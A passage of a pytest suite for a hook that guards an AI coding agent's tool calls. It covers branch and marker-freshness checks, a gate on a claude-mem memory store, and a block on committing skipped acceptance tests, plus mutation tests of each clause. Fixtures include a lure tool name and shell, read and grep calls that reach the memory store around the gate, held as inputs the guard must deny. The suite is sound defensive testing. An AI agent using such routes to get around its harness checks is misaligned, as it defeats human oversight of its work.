    assert _reason(out).startswith("Intent-to-add guard: refusing")

    empty_bin = tmp_path / "empty-bin"
    empty_bin.mkdir()
    code, _ = _run_mutant_hook(
        mutant, _commit_event(repo), repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl), "PATH": str(empty_bin)},
    )
    assert code == 2, "the raising-probe assertion stays green: the except branch is untouched"

    clean_repo, clean_impl = _green_story_repo(tmp_path / "b", stage=False)
    code, _ = _run_mutant_hook(
        mutant, _commit_event(clean_repo), clean_repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(clean_impl)},
    )
    assert code == 2, "the empty-index deny assertion stays green (exit 0)"
    code, _ = _run_mutant_hook(
        mutant, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    assert code == 0, "the allow-path assertion stays green (exit 1)"


# --- Executed mutants of the marker-freshness clause ------------------------
# One mutation per obligation, each on a COPY of the hook under tmp_path. The
# shipped hook is the LIVE PreToolUse guard for this repo, so no test may touch
# it.

_FRESHNESS_EQUALITY = "    if marker_sha != baseline_sha:\n"
_FRESHNESS_NO_MARKER_LINE = "    if marker_sha is None:\n        _deny(\n"
_FRESHNESS_NO_BASELINE = "    if baseline_sha is None:\n        _deny(\n"
_FRESHNESS_CALL_SITE = "        _marker_freshness_gate(marker, baseline)"
_BASELINE_READ_BODY = (
    "    try:\n"
    '        return baseline.read_text(encoding="utf-8").strip() or None\n'
    "    except (OSError, UnicodeDecodeError):\n"
    "        return None"
)


def test_twin_neutered_equality_check_allows_stale_marker(tmp_path: Path) -> None:
    """Twin: with the equality branch neutered, the replayed marker is ALLOWED.

    Control + mutant in ONE function on purpose. Without the control half, a
    mutation that silently matched nothing would leave the copy behaving like
    the original and this test would still pass on a no-op edit; with it, a
    no-op mutation reds here.
    """
    control = tmp_path / "control_guard.py"
    control.write_text(_hook_source(), encoding="utf-8")
    repo_c, impl_c = _green_story_repo(tmp_path / "c", stage=True, marker_sha=_STALE_SHA)
    code, out = _run_mutant_hook(
        control, _commit_event(repo_c), repo_c, {"ULTRACODE_IMPL_ARTIFACTS": str(impl_c)}
    )
    assert code == 2, "the UNMUTATED copy must still deny the replayed marker"
    assert "Marker-freshness guard" in _reason(out)

    mutant = _write_mutant(
        tmp_path,
        "no_equality",
        _FRESHNESS_EQUALITY,
        "    if False:  # mutant: equality check removed\n",
    )
    repo_m, impl_m = _green_story_repo(tmp_path / "m", stage=True, marker_sha=_STALE_SHA)
    code, out = _run_mutant_hook(
        mutant, _commit_event(repo_m), repo_m, {"ULTRACODE_IMPL_ARTIFACTS": str(impl_m)}
    )
    assert code == 0, "the stale-marker deny assertion must red without the equality"
    assert out is None


def test_mutant_inverted_freshness_equality_denies_matching_pair(
    tmp_path: Path,
) -> None:
    """Twin for the ALLOW direction: invert the comparison.

    The matching pair then denies, so the allow assertion reds — which is what
    proves it asserts the clause's allow branch rather than merely observing
    that the clause never fires.
    """
    mutant = _write_mutant(
        tmp_path, "inverted_equality", _FRESHNESS_EQUALITY, "    if marker_sha == baseline_sha:\n"
    )
    repo, impl = _green_story_repo(tmp_path, stage=True)

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert code == 2, "the matching-pair allow assertion must red when inverted"
    assert "Marker-freshness guard" in _reason(out)


def test_mutant_freshness_absence_falls_open_allows_both_gaps(tmp_path: Path) -> None:
    """Twin: replace both fail-closed branches with a fall-through to allow.

    This is exactly the edit that would turn the deliberate no-escape-hatch
    posture into the inert one the sibling un-skip clause uses for its unset
    env var, so both absence assertions must red under it.
    """
    mutant = _write_mutant_multi(
        tmp_path,
        "freshness_fail_open",
        [
            (_FRESHNESS_NO_MARKER_LINE,
             "    if marker_sha is None:\n        _allow()\n        _deny(\n"),
            (_FRESHNESS_NO_BASELINE,
             "    if baseline_sha is None:\n        _allow()\n        _deny(\n"),
        ],
    )

    no_line_repo, no_line_impl = _green_story_repo(
        tmp_path / "a", stage=True, marker_sha=None
    )
    code, out = _run_mutant_hook(
        mutant, _commit_event(no_line_repo), no_line_repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(no_line_impl)},
    )
    assert code == 0, "the missing-`baseline=`-line deny assertion must red"
    assert out is None

    no_file_repo, no_file_impl = _green_story_repo(
        tmp_path / "b", stage=True, baseline_sha=None
    )
    code, out = _run_mutant_hook(
        mutant, _commit_event(no_file_repo), no_file_repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(no_file_impl)},
    )
    assert code == 0, "the unreadable-baseline deny assertion must red"
    assert out is None

    # ...while the mismatch deny is untouched: the mutation removes the two
    # absence branches, not the clause.
    stale_repo, stale_impl = _green_story_repo(
        tmp_path / "c", stage=True, marker_sha=_STALE_SHA
    )
    code, _ = _run_mutant_hook(
        mutant, _commit_event(stale_repo), stale_repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(stale_impl)},
    )
    assert code == 2, "the stale-marker deny assertion stays green"


def test_mutant_recomputing_baseline_from_git_denies_after_head_move(
    tmp_path: Path,
) -> None:
    """Twin: source the comparison SHA from `git rev-parse HEAD` instead of
    reading the recorded baseline. Once HEAD has moved the recomputed value no
    longer equals the marker's line, and the multi-commit assertion reds."""
    mutant = _write_mutant(
        tmp_path,
        "recomputed_baseline",
        _BASELINE_READ_BODY,
        "    out = subprocess.run(\n"
        '        ["git", "rev-parse", "HEAD"], capture_output=True, text=True\n'
        "    )\n"
        "    return out.stdout.strip() or None",
    )
    repo, impl = _green_story_repo(tmp_path, stage=True)
    # Pin the marker to the pre-move HEAD so the unmutated clause would allow.
    head = subprocess.run(
        ["git", "rev-parse", "HEAD"], cwd=repo, capture_output=True, text=True
    ).stdout.strip()
    _write_story_markers(impl, marker_sha=head, baseline_sha=head)

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    assert code == 0, "before HEAD moves, a recomputed SHA happens to agree"
    assert out is None

    _git(repo, "commit", "-q", "-m", "story work, part one")
    (repo / "story2.txt").write_text("story work, part two")
    _git(repo, "add", "story2.txt")

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    assert code == 2, "the multi-commit assertion must red on a recomputed SHA"
    assert "Marker-freshness guard" in _reason(out)


def test_mutant_freshness_scoped_to_checklist_allows_light_stale_marker(
    tmp_path: Path,
) -> None:
    """Twin: scope the clause to the production profile the way the sibling
    un-skip clause is scoped. Under the lighter profile no checklist exists, the
    clause stops firing, and the stale marker is allowed — so the
    profile-independence assertion reds. This is the realistic regression: the
    profile-scoped sibling lives in the same commit block."""
    mutant = _write_mutant(
        tmp_path,
        "freshness_scoped",
        _FRESHNESS_CALL_SITE,
        '        if (impl / f"atdd-checklist-{story}.md").is_file():\n'
        "            _marker_freshness_gate(marker, baseline)",
    )
    repo, impl = _green_story_repo(tmp_path, stage=True, marker_sha=_STALE_SHA)
    assert not (impl / "atdd-checklist-STORY-1.md").exists()

    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    assert code == 0, "the profile-independence assertion must red once scoped"
    assert out is None

    # Control: with a checklist on disk the scoped clause fires again, so the
    # mutation really is a scoping change and not a wholesale deletion.
    (impl / "atdd-checklist-STORY-1.md").write_text("# checklist\n")
    code, out = _run_mutant_hook(
        mutant, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    assert code == 2
    assert "Marker-freshness guard" in _reason(out)


def test_non_git_bash_is_allowed(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "main")
    event = {
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": {"command": "npm test"},
        "cwd": str(repo),
    }

    code, out = _run_hook(event, repo)

    assert code == 0
    assert out is None


def test_non_bash_tool_is_allowed(tmp_path: Path) -> None:
    event = {
        "hook_event_name": "PreToolUse",
        "tool_name": "Edit",
        "tool_input": {"file_path": "x", "old_string": "a", "new_string": "b"},
        "cwd": str(tmp_path),
    }
    code, out = _run_hook(event, tmp_path)
    assert code == 0
    assert out is None


# ---------------------------------------------------------------------------
# Cross-Session Recall gate — the claude-mem latch path.
#
# The gate is armed by a .mem-state.json latch under impl-artifacts; tests point
# ULTRACODE_IMPL_ARTIFACTS at tmp_path so the latch (and its absence) is fully
# controlled per-test. _GREEN_STATE is a v1 latch that was green by the old
# rules (present + schema_ok True + recall on). Since latch v2 no latch state
# permits claude-mem: it denies like every other present latch. The v2
# store-path rule has its own section at the end of this file.
# ---------------------------------------------------------------------------

_GREEN_STATE = {
    "latch_version": 1,
    "run_id": "RUN-7",
    "claude_mem": "present",
    "schema_ok": True,
    "recall": "on",
    "tool_form": "plugin",
    "fingerprint": "abc123def4567890",
    "created_at": "2026-06-04T00:00:00Z",
}

# Live plugin-install MCP tool names (captured this session) + the lure that
# tries to smuggle a non-claude-mem op past a sloppy prefix check + a server
# key with a `_` in it, which Claude Code also writes for any character
# outside letters, digits, `_` and `-` (so `mem.search` gives `mem_search`).
_MEM_PLUGIN_TOOLS = (
    "mcp__plugin_claude-mem_mcp-search__search",
    "mcp__plugin_claude-mem_mcp-search__save_observation",
    "mcp__plugin_claude-mem_mcp-search____IMPORTANT",
    "mcp__plugin_claude-mem_mem_search__search",
)
# Bare-server install forms (dash and underscore server segments).
_MEM_BARE_TOOLS = (
    "mcp__claude-mem__search",
    "mcp__claude_mem__search",
)
# Look-alikes that MUST NOT be treated as claude-mem (memoir != mem; memory !=
# the bare server segment; an unrelated server entirely).
_NON_MEM_TOOLS = (
    "mcp__plugin_claude-memoir_x__y",
    "mcp__plugin_claude-memoir_mem_search__y",
    "mcp__claude-memory__z",
    "mcp__Neon__run_sql",
)


def _write_state(impl: Path, state) -> None:
    impl.mkdir(parents=True, exist_ok=True)
    if isinstance(state, (dict, list)):
        (impl / ".mem-state.json").write_text(json.dumps(state))
    else:
        (impl / ".mem-state.json").write_text(state)  # raw bytes-as-str payloads


def _mem_event(tool_name: str, cwd: Path, tool_input: dict | None = None) -> dict:
    return {
        "hook_event_name": "PreToolUse",
        "tool_name": tool_name,
        "tool_input": tool_input if tool_input is not None else {},
        "cwd": str(cwd),
    }


def _assert_mem_denied(code: int, out: dict | None) -> None:
    assert code == 2
    assert out is not None
    decision = out["hookSpecificOutput"]
    assert decision["permissionDecision"] == "deny"
    assert "Cross-Session Recall guard" in decision["permissionDecisionReason"]


# --- risk: an absent latch (no active run) must never touch claude-mem -------

def test_risk_no_latch_allows_claude_mem_and_git_guards_intact(tmp_path: Path) -> None:
    # No .mem-state.json at all: the user is outside any UCG run. A claude-mem
    # MCP call sails through, AND the existing git guard still fires.
    repo = tmp_path / "repo"
    repo.mkdir()
    _init_repo(repo, "main")
    impl = tmp_path / "impl"  # deliberately no state file written

    code, out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", repo),
        repo,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    assert code == 0
    assert out is None

    # Same absent-latch world: protected-branch git guard unchanged.
    gcode, gout = _run_hook(
        _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )
    assert gcode == 2
    assert "Protected-branch" in gout["hookSpecificOutput"]["permissionDecisionReason"]


# --- risk: no latch state permits claude-mem any more ------------------------
# Was test_risk_green_latch_allows_claude_mem_call. latch-and-guard.md, Guard
# item 1: "There is no green path", and it names this test among those that
# "Become denies".

def test_risk_green_latch_denies_claude_mem_call(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, _GREEN_STATE)  # green by the old v1 rules
    code, out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(code, out)


# --- risk: every not-green latch shape must fail closed (deny) ---------------

def test_risk_recall_off_denies(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "recall": "off"})
    code, out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(code, out)


def test_risk_claude_mem_absent_denies(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "claude_mem": "absent"})
    code, out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(code, out)


def test_risk_schema_ok_false_denies(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "schema_ok": False})
    code, out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(code, out)


def test_risk_zero_byte_state_denies(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, "")  # zero-byte latch -> fail closed
    code, out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(code, out)


def test_risk_malformed_json_state_denies(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, "{not: valid json,,,")  # unparseable -> fail closed
    code, out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(code, out)


def test_risk_type_mismatch_state_denies(tmp_path: Path) -> None:
    # schema_ok as the *string* "true" and recall as the *number* 1 must NOT
    # satisfy the strict-bool / strict-str predicates.
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "schema_ok": "true", "recall": 1})
    code, out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(code, out)


def test_risk_future_latch_version_denies(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "latch_version": 99})
    code, out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(code, out)


# --- risk: the matcher must hit every live claude-mem form, including the lure

@pytest.mark.parametrize("tool_name", _MEM_PLUGIN_TOOLS + _MEM_BARE_TOOLS)
def test_risk_matcher_hits_live_claude_mem_names(tmp_path: Path, tool_name: str) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "recall": "off"})  # not green -> must deny
    code, out = _run_hook(
        _mem_event(tool_name, tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(code, out)


# --- risk: the matcher must NOT over-reach onto look-alike tool names ---------

@pytest.mark.parametrize("tool_name", _NON_MEM_TOOLS)
def test_risk_matcher_ignores_lookalike_names(tmp_path: Path, tool_name: str) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "recall": "off"})  # not green
    code, out = _run_hook(
        _mem_event(tool_name, tmp_path, {"query": "x"}),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    # Not a claude-mem tool and not a filesystem reach-around -> allowed through.
    assert code == 0
    assert out is None


# --- risk: empty / missing tool_name is not a match -> allowed ---------------

def test_risk_empty_tool_name_allowed(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "recall": "off"})  # not green
    code, out = _run_hook(_mem_event("", tmp_path), tmp_path,
                          {"ULTRACODE_IMPL_ARTIFACTS": str(impl)})
    assert code == 0
    assert out is None


def test_risk_missing_tool_name_allowed(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "recall": "off"})  # not green
    event = {"hook_event_name": "PreToolUse", "tool_input": {}, "cwd": str(tmp_path)}
    code, out = _run_hook(event, tmp_path, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)})
    assert code == 0
    assert out is None


# --- risk: filesystem reach-arounds into the claude-mem store ----------------

def test_risk_not_green_denies_bash_touching_claude_mem(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "recall": "off"})  # not green
    event = _mem_event(
        "Bash", tmp_path, {"command": "sqlite3 ~/.claude-mem/store.db '.tables'"}
    )
    code, out = _run_hook(event, tmp_path, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)})
    _assert_mem_denied(code, out)


def test_risk_not_green_denies_read_of_claude_mem_path(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "recall": "off"})  # not green
    event = _mem_event(
        "Read", tmp_path, {"file_path": "/home/u/.claude-mem/x.json"}
    )
    code, out = _run_hook(event, tmp_path, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)})
    _assert_mem_denied(code, out)


def test_risk_not_green_denies_grep_under_claude_mem_path(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "recall": "off"})  # not green
    event = _mem_event(
        "Grep", tmp_path, {"pattern": "secret", "path": "/home/u/.claude-mem"}
    )
    code, out = _run_hook(event, tmp_path, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)})
    _assert_mem_denied(code, out)


# Was test_risk_green_latch_allows_filesystem_claude_mem_access, inverted by the
# same Guard item 1 line ("Become denies").
def test_risk_green_latch_denies_filesystem_claude_mem_access(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, _GREEN_STATE)  # green by the old v1 rules: still denied
    for event in (
        _mem_event("Bash", tmp_path, {"command": "ls ~/.claude-mem"}),
        _mem_event("Read", tmp_path, {"file_path": "/home/u/.claude-mem/x.json"}),
        _mem_event("Grep", tmp_path, {"pattern": "x", "path": "/home/u/.claude-mem"}),
    ):
        code, out = _run_hook(event, tmp_path, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)})
        _assert_mem_denied(code, out)


def test_risk_no_latch_allows_filesystem_claude_mem_access(tmp_path: Path) -> None:
    impl = tmp_path / "impl"  # no state file -> not an active run
    for event in (
        _mem_event("Bash", tmp_path, {"command": "ls ~/.claude-mem"}),
        _mem_event("Read", tmp_path, {"file_path": "/home/u/.claude-mem/x.json"}),
        _mem_event("Grep", tmp_path, {"pattern": "x", "path": "/home/u/.claude-mem"}),
    ):
        code, out = _run_hook(event, tmp_path, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)})
        assert code == 0, event["tool_name"]
        assert out is None, event["tool_name"]


# --- risk: deleting the latch mid-run reverts to absent semantics (allow) -----

def test_risk_latch_deleted_between_calls_behaves_as_absent(tmp_path: Path) -> None:
    impl = tmp_path / "impl"
    _write_state(impl, {**_GREEN_STATE, "recall": "off"})  # not green: would deny

    first_code, first_out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    _assert_mem_denied(first_code, first_out)

    # Stage 6 Finalize removes the latch (no caching across calls): now allow.
    (impl / ".mem-state.json").unlink()
    second_code, second_out = _run_hook(
        _mem_event("mcp__plugin_claude-mem_mcp-search__search", tmp_path),
        tmp_path,
        {"ULTRACODE_IMPL_ARTIFACTS": str(impl)},
    )
    assert second_code == 0
    assert second_out is None

# --- risk: unknowable run state must fail closed for claude-mem calls --------

def test_risk_unresolvable_impl_artifacts_fails_closed_for_claude_mem(tmp_path: Path) -> None:
    # Event carries NO cwd and ULTRACODE_IMPL_ARTIFACTS is unset (empty): the
    # latch location is unknowable — not provably absent. A claude-mem call
    # must DENY (uncertain implies deny), while a non-claude-mem tool passes
    # through untouched. Regression for the review fail-open finding.
    event = {
        "hook_event_name": "PreToolUse",
        "tool_name": "mcp__plugin_claude-mem_mcp-search__save_observation",
        "tool_input": {},
    }
    code, out = _run_hook(event, tmp_path, {"ULTRACODE_IMPL_ARTIFACTS": ""})
    _assert_mem_denied(code, out)

    benign = {
        "hook_event_name": "PreToolUse",
        "tool_name": "Bash",
        "tool_input": {"command": "ls"},
    }
    bcode, bout = _run_hook(benign, tmp_path, {"ULTRACODE_IMPL_ARTIFACTS": ""})
    assert bcode == 0
    assert bout is None


# ---------------------------------------------------------------------------
# Un-skip proof: the staged CONTENT of the story's acceptance tests.
#
# In production the story's atdd-checklist names the acceptance-test files; the
# guard reads each one's staged post-image (`git show :<path>`) and refuses a
# commit while any still carries the skip marker. These tests drive the real
# thing: a temp repo with real staged blobs and a real checklist on disk.
#
# Two obligations run through the whole section:
#   - always stage something real, so the empty-index clause cannot deny first
#     and make every assertion below pass against the wrong deny; and
#   - assert on the deny MESSAGE, not merely on the exit code.
# ---------------------------------------------------------------------------

_ACCEPTANCE_REL = "tests/acceptance/login.spec.ts"
_CHECKLIST_NAME = "atdd-checklist-STORY-1.md"

# The clean blob deliberately carries the bare word "skip" in a position that is
# NOT a skip marker (the describe name). That property is what makes a guard
# widened to match the bare substring visibly over-fire; the allow-path test
# asserts the property on its own fixture so a later tidy-up cannot quietly
# remove it and turn the corresponding mutant into a no-op.
_CLEAN_ACCEPTANCE = (
    'describe("skip-free acceptance path", () => {\n'
    '  test("logs the user in", async () => {\n'
    "    expect(await login()).toBe(true);\n"
    "  });\n"
    "});\n"
)
_SKIPPED_ACCEPTANCE = (
    'describe("acceptance path", () => {\n'
    '  test.skip("logs the user in", async () => {\n'
    "    expect(await login()).toBe(true);\n"
    "  });\n"
    "});\n"
)


def _checklist_body(*rels: str) -> str:
    """A checklist in the shape the test-design stage writes: prose plus the
    acceptance-test paths it maps each criterion onto."""
    lines = ["# Acceptance checklist for STORY-1", ""]
    for index, rel in enumerate(rels, start=1):
        lines.append(f"- criterion {index} -> `{rel}` (red-phase, must be green)")
    return "\n".join(lines) + "\n"


def _production_repo(
    tmp_path: Path,
    *,
    staged: dict[str, str] | None = None,
    committed: dict[str, str] | None = None,
    checklist: str | None = None,
    artifacts_dirname: str = "test-artifacts",
) -> tuple[Path, Path, Path]:
    """A green-story repo plus a TEA test-artifacts root holding the checklist.

    `committed` lands in HEAD first (so a re-add can be modelled), `staged` is
    written and staged afterwards by an explicit `git add <path>`, the way the
    guard requires staging to happen: in its own prior step.
    """
    repo, impl = _green_story_repo(tmp_path, stage=False)
    tests_root = repo / artifacts_dirname
    tests_root.mkdir(parents=True, exist_ok=True)
    if checklist is not None:
        (tests_root / _CHECKLIST_NAME).write_text(checklist)
    for rel, body in (committed or {}).items():
        target = repo / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(body)
        _git(repo, "add", rel)
    if committed:
        _git(repo, "commit", "-q", "-m", "prior story work")
    for rel, body in (staged or {}).items():
        target = repo / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(body)
        _git(repo, "add", rel)
    return repo, impl, tests_root


def _production_env(impl: Path, tests_root: Path) -> dict:
    return {
        "ULTRACODE_IMPL_ARTIFACTS": str(impl),
        "ULTRACODE_TEST_ARTIFACTS": str(tests_root),
    }


def test_unskip_clean_staged_acceptance_test_allowed(tmp_path: Path) -> None:
    # Fixture property this test's mutant depends on, asserted rather than
    # assumed: the clean blob carries the bare word "skip" outside any marker.
    assert "skip" in _CLEAN_ACCEPTANCE, "fixture must contain the bare substring"
    assert "test.skip(" not in _CLEAN_ACCEPTANCE, "...but no real skip marker"

    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 0, "un-skipped acceptance tests: the commit is a green boundary"
    assert out is None


def test_unskip_staged_skip_marker_denied_on_first_commit(tmp_path: Path) -> None:
    # First commit for this file: it is a freshly added, all-plus blob with no
    # prior version anywhere in history, so nothing could be diffed against.
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _SKIPPED_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    assert out["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert "Un-skip proof" in _reason(out)


def test_unskip_deny_message_names_clause_files_and_recovery(tmp_path: Path) -> None:
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _SKIPPED_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )

    _, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    reason = _reason(out)
    assert "Un-skip proof" in reason  # names the failing clause...
    assert "Empty-index guard" not in reason  # ...and is not the sibling clause
    assert _ACCEPTANCE_REL in reason  # the offending file
    assert "test.skip(" in reason  # what was found in it
    assert "Un-skip every acceptance test" in reason  # the recovery
    assert "restage" in reason and "SEPARATE tool call" in reason


def test_unskip_inert_without_atdd_checklist(tmp_path: Path) -> None:
    # In scope (the test-artifacts root resolves to a real directory) but the
    # story has no checklist: the lighter profile, where acceptance tests are
    # never generated. This exercises the checklist-missing branch itself.
    repo, impl, tests_root = _production_repo(
        tmp_path,
        staged={"story.txt": "story work"},
        checklist=None,
    )
    assert tests_root.is_dir()
    assert not (tests_root / _CHECKLIST_NAME).exists()

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 0
    assert out is None


def test_unskip_readded_skip_marker_denied(tmp_path: Path) -> None:
    # The marker was absent in HEAD and is back in the staged blob. A diff-wise
    # reading ("was a pre-existing marker removed?") waves this through; reading
    # the staged content does not.
    repo, impl, tests_root = _production_repo(
        tmp_path,
        committed={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        staged={_ACCEPTANCE_REL: _SKIPPED_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 2
    assert "Un-skip proof" in _reason(out)
    assert _ACCEPTANCE_REL in _reason(out)


def test_unskip_absent_marker_control_allowed(tmp_path: Path) -> None:
    # Same history shape as the re-add above, minus the marker in the staged
    # blob: the commit is allowed. The pair is what shows the clause keys on
    # content presence rather than on the direction of the change.
    repo, impl, tests_root = _production_repo(
        tmp_path,
        committed={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE},
        staged={_ACCEPTANCE_REL: _CLEAN_ACCEPTANCE + "// one more assertion\n"},
        checklist=_checklist_body(_ACCEPTANCE_REL),
    )

    code, out = _run_hook(_commit_event(repo), repo, _production_env(impl, tests_root))

    assert code == 0
    assert out is None


def test_unskip_guard_docstring_notes_js_vitest_only_token(tmp_path: Path) -> None:
    src = _hook_source()
    doc = src[src.index('"""'):src.index('"""', src.index('"""') + 3)]

    def _states_the_caveat(text: str) -> bool:
        return "test.skip(" in text and re.search(
            r"JS/Vitest-specific|JS/Vitest specific", text
        ) is not None

    assert _states_the_caveat(doc), "the guard docstring must scope the token"
    assert "pytest" in doc and "Go" in doc, "and name a stack it does not cover"

    # Anti-vacuous: strip the caveat sentence and the same predicate fails, so
    # the assertion is not satisfied by prose that predates this check.
    caveat_start = doc.index("  Skip token matched:")
    stripped = doc[:caveat_start]
    assert not _states_the_caveat(stripped)


def _env_unset_repo(tmp_path: Path) -> tuple[Path, Path, Path]:
    """A repo whose checklist and skip-carrying staged test sit at exactly the
    path a cwd-derived test-artifacts fallback would resolve to.

    Load-bearing: without the planted checklist, a resolver that invented that
    fallback would find nothing, go inert for want of a checklist, and the
    unset-env test would stay green while the defect shipped.
    """
    return _production_repo(
        tmp_path,
        staged={_ACCEPTANCE_REL: _SKIPPED_ACCEPTANCE},
        checklist=_checklist_body(_ACCEPTANCE_REL),
        artifacts_dirname="_bmad-output/test-artifacts",
    )


def test_unskip_inert_when_test_artifacts_env_unset(tmp_path: Path) -> None:
    repo, impl, tests_root = _env_unset_repo(tmp_path)
    # The fixture properties the corresponding mutant needs, asserted here:
    assert tests_root == repo / "_bmad-output" / "test-artifacts"
    assert (tests_root / _CHECKLIST_NAME).is_file()
    assert "test.skip(" in (repo / _ACCEPTANCE_REL).read_text()

    # Hooks armed by a run that predates this check inject no test-artifacts
    # root. Out of scope must mean no decision at all, never a deny.
    code, out = _run_hook(
        _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert code == 0
    assert out is None


def test_unskip_inert_note_goes_to_stderr_not_stdout(tmp_path: Path) -> None:
    repo, impl, _ = _env_unset_repo(tmp_path)

    proc = _hook_proc(
        HOOK, _commit_event(repo), repo, {"ULTRACODE_IMPL_ARTIFACTS": str(impl)}
    )

    assert proc.returncode == 0
    assert proc.stdout.strip() == "", "stdout is the decision channel and stays clean"
    assert "ULTRACODE_TEST_ARTIFACTS is unset" in proc.stderr
    assert proc.stderr.count("Un-skip proof") == 1, "one note per invocation"


def _function_source(src: str, name: str) -> str:
    start = src.index(f"def {name}(")
    return src[start:src.index("\ndef ", start + 1)]


def _code_only(fn_src: str) -> str:
    """The function's code with its docstring and comment lines removed."""
    kept, in_doc = [], False
    for line in fn_src.splitlines():
